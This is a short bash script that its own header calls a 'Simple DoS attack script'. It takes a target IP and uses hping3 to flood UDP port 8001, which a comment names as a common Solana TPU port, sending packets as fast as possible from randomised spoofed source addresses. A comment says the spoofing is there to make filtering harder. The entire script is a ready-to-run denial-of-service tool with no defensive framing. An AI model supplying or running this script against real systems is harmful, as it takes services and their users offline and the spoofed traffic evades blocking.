#!/bin/bash
# Simple DoS attack script using hping3

# Check for target IP
if [ -z "$1" ]; then
  echo "Usage: $0 <TARGET_IP>"
  exit 1
fi

TARGET_IP=$1
# Target a common Solana TPU port.
TARGET_PORT=8001

# -2: UDP mode
# -p: Target port
# --flood: Send packets as fast as possible. No reply display.
# --rand-source: Use random source IP addresses to make filtering harder.
echo "Starting UDP flood against $TARGET_IP:$TARGET_PORT..."
echo "Press Ctrl+C to stop."

sudo hping3 --udp --rand-source --flood -p $TARGET_PORT $TARGET_IP
